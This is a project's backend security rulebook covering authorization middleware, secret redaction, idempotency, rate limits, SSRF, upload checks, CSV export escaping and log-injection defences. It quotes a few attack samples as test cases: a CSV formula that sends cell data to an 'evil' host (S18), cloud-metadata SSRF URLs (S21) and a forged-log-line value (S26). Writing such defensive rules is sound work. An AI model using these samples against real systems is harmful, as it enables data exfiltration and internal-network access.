# Rules S — Security

Implementation patterns (PASETO, `authenticate`, `requirePerm`, permission registry) live in
the `backend-auth` skill. The review procedure lives in `backend-security-review`.
`bun run check:security` (`scripts/check-security-quality.ts`) scans changed backend files for
BSEC001–BSEC005 and requires a security evidence file.

## S01 — Explicit authorization on every route (BSEC001)

```ts
// Example only: Ticketing has no distribution-center module yet.
distributionCenterRoute.post(
    "/",
    requirePerm(PERMISSIONS.distributionCenterWrite.key),   // first middleware after the path
    validate("json", RequestDistributionCenterSchema),
    createHandler,
);
```

- `app.routes.ts` applies `authenticate` (no or invalid Bearer token → 401; session ended or
  past its 12 h limit → 401) to everything under `/api/app`. There is no `requireActive`.
- `requirePerm(key)` returns 403 when the token's `perms` lack the key. `is_system: true`
  bypasses it. `requireAnyPerm(...keys)` passes on any one key.
- Every route gates itself. No route relies on a parent router. Sub-routes such as
  `/import/preview`, `/import/status/:id`, `/export`, `/report/csv`, `/trash/clean` are the
  most common misses. BSEC001 fails a route registration without `requirePerm`/`requireAnyPerm`.
- Map: list/detail/summary/export/preview/status → `*:read`; create → `*:create` or `*:write`;
  update → `*:update` or `*:write`; delete → `*:delete`; restore → `*:restore`; sensitive actions
  → their own key (S14). Follow the keys the module already has in the registry.
- Ticketing has no `requireSystem` and no local login. A permission key limits a route; `is_system: true`
  bypasses the check.
- Public routes live only in `src/modules/auth/` (SSO login, callback, back-channel logout,
  refresh, logout) and `/health`.
- Exception, **authenticated-only**: a self-service handler under `modules/application/me/` has no
  `requirePerm` (BSEC001 skips that folder). It reads only the own SSO session of the token, for
  example `GET /api/app/me` (S05). Do not use it when a permission key fits, or when the handler
  reaches data of another person.
- Tests for the exception: 401 without a token; own-session scope (the data of the token only).
  There is no 403 test, because there is no permission.
- Exception, **SSO protocol**: the routes under `modules/auth/` have no `requirePerm` (BSEC001
  skips that folder). They are `/api/auth/sso/login`, `/api/auth/sso/callback`,
  `/api/auth/sso/backchannel-logout`, `/api/auth/refresh`, and `/api/auth/logout`. The authority
  of each route is its own credential: the state cookie (login, callback), the signed logout
  token (back-channel logout), or the refresh cookie (refresh, logout).
- Tests for the SSO protocol: each route rejects a missing, wrong, or replayed credential. There
  is no 403 test, because there is no permission.
- Global lookup read: none in Ticketing. `GLOBAL_LOOKUP_READ_ROUTES` in
  `scripts/check-security-quality.ts` is empty. Add a row to this catalog, with an owner decision
  recorded in a plan, before you add a route to that list.

## S02 — Activity log on every mutation (R002)

Every POST/PUT/PATCH/DELETE handler calls `logActivity(c, activity, description)` after the
service succeeds and before `sendSuccess`. GET handlers never log. `activity` is
`CREATE | UPDATE | DELETE | CLEAN | LOGIN | LOGOUT`. R002 keeps an exemption list in
`scripts/conventions/r002-log-activity.ts` (`refreshHandler`, enqueue-only and preview
handlers); each entry carries its reason. Documents with history also write a change row
(for example `replenishmentPlanChange`, an example name) inside the transaction. Pattern: `../audit-log.md`.

## S03 — Logs contain no secrets

Never log tokens, passwords, password hashes, the `Authorization` header, cookies, or API keys.
Log ids, slugs, counts, and outcomes.

`requestLogger` (`src/middleware/request.logger.ts`) logs the validated query and the JSON body
of POST/PUT/PATCH requests. `src/lib/logger.ts` redacts every key that matches `SENSITIVE_KEY`
(`password`, `token`, `secret`, `key`, `api_key`, `authorization`, `cookie`, `auth`,
`credential`, `hash` as a prefix). A new secret field with another name (`pin`, `otp`) MUST be
renamed to match, or the pattern MUST be extended in the same change. Never log a body yourself.

## S04 — Secrets come from the environment

Database URL, `PASETO_LOCAL_KEY`, ERP OIDC client secret, storage or provider credentials, and integration secrets are
read in `src/config/env.ts` (envalid; it fails at start when a required value is missing or
`PASETO_LOCAL_KEY` is not 64 hex characters). They never appear in code, tests, fixtures, or
committed files. `**/.env.*` is gitignored. `apps/api/.env.example` lists the names with empty or
placeholder values. Tests use the fixed test key from CI or `.env.test`.

## S05 — Ownership and scope checks (IDOR)

A permission says "may read imports". It does not say "may read this import". When data belongs
to a user, the service checks it:

```ts
// Example only (no Ticketing helper yet): a preview cache that stores its owner
const cache = await getImportPreview(importId, actorEmail); // null when another user owns it
if (!cache) throw new NotFoundError("Preview tidak ditemukan");             // 404, not 403
```

- Self-service routes (`/api/app/me/*`) take the account id from the token, never from the path.
- An actor cannot decide their own document (S14).
- Return 404 for an out-of-scope id, so the response does not confirm the id exists.

## S06 — Request size limits

`src/app.ts` sets no global body limit. Each route that reads a large body sets its own:

```ts
bodyLimit({ maxSize: REPORT_MAX_BODY_BYTES, onError: () => { throw new PayloadTooLargeError("Report body exceeds 16 MiB."); } })
```

Auth routes cap the body at 16 KiB (`src/middleware/rate.limit.ts`). A file upload goes through
one helper in `src/lib/` that checks `Content-Length` and the file size (10 MB) before it reads
the bytes (no Ticketing helper yet; the `file-upload` skill holds the template). Never derive a storage key from the user's file name (S19).

## S07 — CORS

`src/app.ts` reflects any origin when `NODE_ENV=development` and allows only `CORS_ORIGINS`
otherwise, with `credentials: true`. Never widen the production branch. `secureHeaders` sets
HSTS, CSP, `X-Frame-Options: DENY`, and `nosniff`; keep them.

## S08 — Supply chain

CI installs with `bun install --frozen-lockfile`. After a dependency change, run `bun audit` and
fix or document each advisory in the PR (G15).

## Fraud and integrity (S09–S19)

The examples below use stock positions, replenishment plans, and demand forecasts from the
template these rules came from; Ticketing has none of them. The same rules apply to tickets,
approvals, and assignments. A staff member or an API client can try to read or change them. Each rule below closes one class of fraud or error. Every module
README lists its own abuse cases; T11 turns each one into a test.

## S09 — Tenant isolation: not applicable

Ticketing has no tenant and no organization boundary (`docs/product-context.md`, `AGENTS.md` → Open
decisions). Do not add `tenant_id` and do not claim isolation between organizations. Scope
rules inside one deployment use S05. A design that needs isolation is an open decision first.

## S10 — Server-computed authority and money fields

**Why.** A client sends `"status": "APPROVED"` on a replenishment plan draft, a larger `quantity`, or another
user's email as `created_by`. A server that stores what it receives lets the client approve its
own plan with its own numbers.

**Pattern.** The Request schema carries ids or slugs, quantities, and user text. The service
loads reference data and rules from the database and sets the rest:

- `updated_by` / `created_by` = the token's email (`(c.get("user") as RequestUser).email`), passed
  as `actorEmail`.
- Document numbers come from a locked sequence (no Ticketing reference yet; follow the template).
- Status transitions (`DRAFT` → `APPROVED` → `RELEASED`) are set by the service, with the actor.
- Timestamps come from `@default(now())`/`@updatedAt`; `occurred_on` from the client is checked
  against an allowed window.
- Because `z.object` strips unknown keys, a computed field must not appear in the Request schema.

**Test.** A request with an extra `status` or `created_by` stores the server value. A strict
schema (`.strict()`) returns 422.

## S11 — Idempotency keys for stock, money, and documents

**Why.** The network drops the response of "approve plan". The browser retries, or the user
clicks twice. Without a key, the allocation runs twice.

**Pattern** (no Ticketing reference yet; follow the template; `replenishment-plan` is an example name):

1. The Request schema has `idempotency_key: z.string().uuid()` (in the body, not a header).
2. Scope = operation + actor: `` `${CREATE_SCOPE}:${actor.id}` ``. Another actor's key is a new request.
3. `request_hash = requestHash({...canonical payload})` (a `src/lib/` helper:
   SHA-256 of the sorted fields).
4. Replay check first: a row with the same scope and key → same hash returns the first result
   with `replayed: true`; another hash throws 409 `IDEMPOTENCY_CONFLICT`.
5. In the transaction: take the document lock, check the replay again, then write the effect with
   `idempotency_scope`, `idempotency_key`, `request_hash` on the effect row.
   `@@unique([idempotency_scope, idempotency_key])` is the final judge.
6. A concurrent identical request that loses the unique race catches P2002 and returns the
   winner's result (`resolveConcurrent`).

```ts
// Example only: Ticketing has no replenishment-plan module yet.
const replay = await findReplay(prisma, scope, data.idempotency_key, requestHash);
if (replay) return { document: replay, replayed: true };
try {
    const outcome = await prisma.$transaction(async (tx) => {
        await lockPlan(tx, slug);                                                  // lock
        const concurrent = await findReplay(tx, scope, data.idempotency_key, requestHash);
        if (concurrent) return { replay: concurrent };
        /* effect rows carry idempotency_scope, idempotency_key, request_hash */
    });
} catch (err) {
    return resolveConcurrent(err, scope, data.idempotency_key, requestHash);
}
```

**Test.** T08.

## S12 — Money and quantity invariants

**Why.** A user enters quantity `-5`, so an allocation grows when it should shrink. A float total drifts by a
rupiah per line.

**Pattern.**
- zod: `z.number().positive()` for quantities and amounts unless zero is valid.
- Prisma `Decimal @db.Decimal(p, s)`; arithmetic with `Prisma.Decimal` methods, never `number` (D07).
- Named `CHECK` constraints in the migration (`stock_positions_on_hand_quantity_nonnegative_check`), mapped to a
  business error.
- Quantity changes through a guarded update (D08) that refuses a negative result.

**Test.** Quantity 0 or negative → 422; an allocation above the available quantity → 400 and the
quantity unchanged; a direct SQL write that breaks a `CHECK` fails.

## S13 — Posted records are immutable

**Why.** After a period closes, a staff member edits a stock-position adjustment to hide a missing unit,
or deletes a released plan.

**Pattern.** Released replenishment plans, stock-position adjustments, and approvals have no update
or delete path. A correction is a new row (all names are examples; no Ticketing module exists yet):
- `ReplenishmentPlan.reversal_of_id @unique` (one reversal per plan) and status `CANCELLED`;
- a correction row with `correction_of_id` for an adjustment correction.
Period rules: demand forecast and stock-position postings check the allowed period (a period-lock
helper; no Ticketing reference yet).

**Test.** No update or delete function exists for posted tables (review). A reversal restores the
quantity; a second reversal → 409; a posting outside the period window → 400.

## S14 — Separation of duties

**Why.** A user approves their own replenishment plan. A user releases a plan that they alone prepared and approved.

**Pattern.**
- One permission key per sensitive action (for example `ticketing:replenishment-plan:approve`,
  `ticketing:replenishment-plan:release`; a real key also goes into the regenerated ERP manifest (ADR 0011)), never a generic `write`.
- A required `reason` on reversals, corrections, and cancellations.
- The service blocks self-decisions: `if (actor.email === plan.created_by) throw approvalActorInvalid(...)`.
- Ticketing has no role or position assignment: permissions come from the ERP ID token (ADR 0007).
- The change row holds `before` and `after` (`replenishmentPlanChange`).

**Test.** The creator approves their own plan → 400 `REPLENISHMENT_APPROVAL_ACTOR_INVALID`. An actor
without the key approves a plan → 403. The change row has `before`, `after`, and `reason`.

## S15 — Rate limits and lockout

**Why.** An attacker guesses a key or replays a token, or a script floods an expensive endpoint.

**Pattern** (`src/middleware/rate.limit.ts`, Redis sliding window):
- A global limiter in `src/app.ts`: per account (from a valid access token) or per IP; temporary
  block in production. It is off when `NODE_ENV=test`.
- SSO login start, callback, and back-channel logout: per-IP limiters (`src/modules/auth/sso/sso.route.ts`).
- Refresh: a per-IP limiter and a per-session limiter (`src/modules/auth/auth.route.ts`).
- Integration API: per client (`integration.routes.ts`, `INTEGRATION_RATE_LIMIT_PER_MIN`).
- The client IP comes from `getConnInfo`, not from `X-Forwarded-For`.
- Ticketing has no password login: ERP-FLAMBOYAN owns the login form and its lockout (ADR 0007).

**Test.** N + 1 attempts → 429. An unknown and a revoked integration key give equal bodies.

## S16 — Verified external callbacks

Ticketing has no inbound webhook today. Integration clients call `/api/integration/v1` with an API key
(`authenticateIntegration`, `requireScope`). The first webhook needs: HMAC over the raw body with
a constant-time compare (`crypto.timingSafeEqual`), a timestamp window of 5 minutes or less, a
unique provider event id (replay → 200, no effect), and a re-read from the provider before any
state change. Design it with the user first.

## S17 — Audit records that cannot change

**Why.** The activity log (`logging_activities`) is operational. Users with `ticketing:activity-log:clean`
can prune it (`src/queues/activity-log.processor.ts`).
It does not prove who changed a posted record.

**Pattern.** Durable history lives in domain tables written in the same transaction as the change:
`<document>_changes` tables (for example `replenishment_plan_changes`, an example name), reversal and correction rows.
- MUST NOT add an update or delete path to these tables.
- Redact before you write `before`/`after`: no passwords, tokens, or file contents (S03).

## S18 — Exports

**Why.** A staff member exports the full replenishment plan list before leaving. Or a distribution center name
`=HYPERLINK("http://evil/?"&A1,"Klik")` runs as a formula when someone opens the CSV.

**Pattern.**
- Permission: the module's `*:read` key, or a dedicated `*:export` key when the module has one
  (for example `ticketing:replenishment-plan:export`).
- Cap: `REPORT_MAX_ROWS = 50_000`, checked with `count()` before rendering → 400 with a filter
  hint (no Ticketing helper yet; the `export-csv` skill holds the template).
- Escaping: cells that start with `=`, `+`, `-`, `@`, tab, or CR get a `'` prefix
  (no Ticketing helper yet; see the `export-csv` skill).
- Report exports write `logActivity(c, "CREATE", "Report <module>: csv, scope=…")`.
- Details: the `export-csv` skill.

## S19 — Uploads

**Why.** A user uploads an HTML file named `scan.png`. The server serves it inline and the script
steals a session.

**Pattern.**
- CSV import: an upload helper checks multipart, size (10 MB), and a MIME allowlist before
  reading (no Ticketing helper yet; see the `file-upload` skill).
- Documents and images: a `src/lib/` helper checks 50 MiB and the magic bytes (PDF, PNG, JPEG,
  WebP); the declared MIME must match (no Ticketing helper yet).
- Storage key: `<module>/<entityId>/<uuid>.<ext>`, built by the server. Never the user's file name.
- Download: a presigned URL with a short TTL; never serve user content inline from the API domain.

**Test.** HTML bytes with a `.png` type → 400 `DOCUMENT_FILE_INVALID`; a file over the limit →
413; the stored key never contains the original name.

## Identity, outbound calls, cost, surface (S20–S26)

These rules cover the OWASP API Security Top 10 (2023) items that S01–S19 do not. Each rule
states the target. Where Ticketing does not meet the target today, the rule names the gap. A change
that touches the gap fixes it or records it in the review.

## S20 — One identity per route group

**Why.** An integration client that calls an application route, or a user token that works on
the integration API, merges two identities. A route that reads a `role` from the body lets a
user call functions they do not hold (OWASP API5).

**Pattern.** Each group has one credential and one middleware:
- `/api/app/*`: `authenticate` (`src/middleware/auth.ts`) accepts only a PASETO access token.
  `decryptAccess` rejects any token whose `type` is not `"access"` (`src/lib/paseto.ts:49`), so a
  refresh token or an integration key is 401.
- `/api/integration/v1/*`: `authenticateIntegration` (`src/middleware/integration-auth.ts:42`)
  accepts only an `erp_<prefix>_<secret>` key (`src/lib/integration-key.ts:4`). A user token
  does not match the key pattern, so it is 401 `INTEGRATION_UNAUTHORIZED`.
- `/api/auth/refresh`: only a refresh token (`decryptRefresh`, `type: "refresh"`).
- The actor, role, permissions, and `is_system` come from the verified credential. Never from a
  path, a header, or a body field (S10).

**Test.** A user access token on an integration route → 401 (`src/test/integration/integration-auth.test.ts:42`).
An integration key on one `/api/app/*` route → 401. A refresh token as the Bearer token on one
`/api/app/*` route → 401. Gap: no route test covers the last two today (`paseto.test.ts` covers the
`type` check only at unit level). Add both when a change touches `authenticate` or adds a route group.

## S21 — No server-side request to a user-supplied URL (SSRF)

**Why.** A setting or a job payload holds `http://169.254.169.254/` or an internal host. The API
or the worker fetches it and leaks cloud credentials or internal data (OWASP API7).

**Current state.** Ticketing fetches only fixed hosts. The ERP OIDC issuer comes from `env.ts`
(`ERP_OIDC_ISSUER`), never from a request. No storage, Google, or other outbound client exists
yet. A new outbound client takes its host from `env.ts` and signs only keys that the server
generated (S19).

**Pattern** (for the first feature that needs a user or setting URL): allow only `https` and a
host allowlist. Resolve the host, then reject private, loopback, link-local, and metadata ranges
on the resolved address. Disable redirects, or check each hop again. Set a timeout (C04) and a
response size cap. Design it with the user first.

**Test.** `http://127.0.0.1`, `http://169.254.169.254`, a host that resolves to `10.0.0.1`, and a
redirect to an internal host are each rejected.

## S22 — Bounded cost per request (resource consumption)

**Why.** One slow query, one huge array in a body, or one unindexed `contains` search on a large
table holds pool connections. Then every user waits (OWASP API4).

**Pattern (target).**
- Database: `statement_timeout` and `idle_in_transaction_session_timeout` on every API and
  worker connection, and a pool `connectionTimeoutMillis`. A job that needs longer sets
  `SET LOCAL statement_timeout` inside its transaction.
- Request: the Hono `timeout(60000)` in `src/app.ts:76` stays on (504 after 60 s).
- Lists: `take` has a hard maximum in the shared Query schema (D10). `GetPagination`
  (`src/lib/utils/pagination.ts:1`) does not cap `take`; the schema must.
- Bodies: `bodyLimit` on routes that read a large body (S06); auth routes cap at 16 KiB.
- Request schemas: every array and string in `@ticketing/shared` has `.max()`.
- Search: free-text search on a large table uses a `gin_trgm_ops` index
  (`<table>_name_trgm_idx`; no Ticketing table has one yet) or a prefix match.
- `sanitizer` (`src/middleware/sanitizer.ts:5`) rejects a query value over 2,000 characters.

**Gaps today.**
- `src/config/prisma.ts:6` builds the `pg` pool with only `connectionString`: no
  `statement_timeout`, no `idle_in_transaction_session_timeout`, no `connectionTimeoutMillis`.
  The API and the worker share this file. A slow query runs until it ends.
- The 60 s Hono timeout returns 504 but does not cancel the query. A request-path interactive
  transaction with a `timeout` above 60 s outlives the request.
- Not every shared `z.array` has `.max()`. Check each array in the change.

Review flags a new unbounded query, array, or string. Fixing the pool gap is a separate task
that needs the user's decision.

**Test.** A body with an array over the cap → 422 from `validate`. A body over a route
`bodyLimit` → 413. A list with `take` over the maximum → 422. A query value over 2,000
characters → 400 `INVALID_INPUT`.

## S23 — Third-party responses are untrusted

**Why.** A third-party service returns an unexpected shape, a huge body, or a wrong value. Trusting it
stores a wrong value that later drives a replenishment plan (OWASP API10).

**Pattern.** Parse the response into a known shape and validate it. Set a timeout (C04) and cap
the body size. Re-check a value that changes money or status before you store it.

**Current state.** Ticketing has no third-party data consumer yet, apart from the ERP SSO provider.
Apply this pattern to the first one (for example a demand import from ERP or Google Sheets).
Validate each external row with a schema before it changes a record.

## S24 — Known deployed surface

**Why.** A debug route, an open documentation route, or a job board in production gives an
attacker a map or a control panel (OWASP API9).

**Pattern.**
- Public routes are only `/health` (`src/app.ts:92`) and the routes in `src/modules/auth/`.
  Every other route sits under `authenticate` or `authenticateIntegration`.
- The API serves no documentation, debug, or job-board route. The Postman collection is a file
  (`apps/api/docs/postman/ticketing.postman_collection.json`), not a route.
- Every integration route appears in its module docs and the Postman collection. A new route in
  `integration.routes.ts` updates both in the same change.

**Test.** Gap: no test compares the registered integration routes with the Postman collection.
Review checks it by hand.

## S25 — Credential storage

**Why.** A leaked table of plain or fast-hashed secrets gives the attacker every key. A session
that survives a logout keeps a thief logged in (OWASP API2).

**Pattern.**
- Ticketing stores no password. The ERP SSO authenticates the person (ADR 0007).
- Integration keys: only the SHA-256 hash of a 256-bit random secret is stored
  (`src/lib/integration-key.ts:11`). The lookup is by hash; revoked and expired keys fail.
- Refresh tokens: PASETO v3.local; the `refresh_tokens` row holds the `jti`, family, and expiry.
  Each refresh rotates the row in one transaction; a reused token ends the session
  (`end_reason: "REUSE"`, `src/modules/auth/auth.service.ts`).
- Revocation: a logout and an ERP back-channel logout end the `SsoSession`, and its refresh
  tokens stop working.
- Never compare a password, token, or key with `===` on the secret.

**Known limit.** The access token is stateless. After a revoke it stays valid until
`ACCESS_TOKEN_TTL_SEC` (default 900 s, `src/config/env.ts`), with the permissions it was
issued with. `authenticate` checks the `SsoSession` on every request (Redis cache of 30 s), so
an ended session gets 401 at once. A change that needs instant permission loss is an open decision.

**Test.** After a logout, the old refresh token → 401. A reused refresh token ends the
session. A revoked integration key → 401.

## S26 — No injection into logs, headers, or redirects

**Why.** A name with a newline forges a log line. A CR or LF in a header value splits the
response. A user-controlled redirect sends a user to a phishing page.

**Pattern.**
- Put user values in winston metadata (`logger.info("Distribution center created", { slug })`), never in
  the message string. Production uses `winston.format.json()` (`src/lib/logger.ts`), which
  escapes control characters in every field. The development format prints the message as is.
- `requestLogger` (`src/middleware/request.logger.ts:24`) puts only the method, path, status,
  and duration in the message; the query and body go to metadata and pass the redaction.
- Header values come from code constants or validated values. `Content-Disposition` file names
  are built from fixed text, `Date.now()`, or validated numbers (`csvResponse` callers), or are
  encoded with `encodeURIComponent`. Never put raw user text in a header.
- The API sends no redirect today. A new redirect goes only to a fixed path or an allowlisted
  origin. The web app checks `next` itself (FS04).
- `requestId` (`src/middleware/request.ts:4`) echoes a client `x-request-id` without a format
  check. Treat the request id in logs as client data, not as proof.

**Test.** A body field `"A\nINFO forged"` produces one JSON log line in the production format.

## Other checks for the security review

- Workers validate `job.data` with the payload schema before use (BSEC005, J06).
- Job payloads carry no secrets or tokens (J04).
- Redis keys are built from validated ids, never raw input; the import cache key holds the owner.
- Password hashing and credential storage: S25. Rate limits for credential endpoints: S15.
- Outbound calls and third-party data: S21, S23, C04.
- A Google Sheets write (when a sheet sync exists) uses `valueInputOption: "USER_ENTERED"`, so a cell value that starts with
  `=` becomes a formula in the sheet. Escape user text before a sheet write (S18).
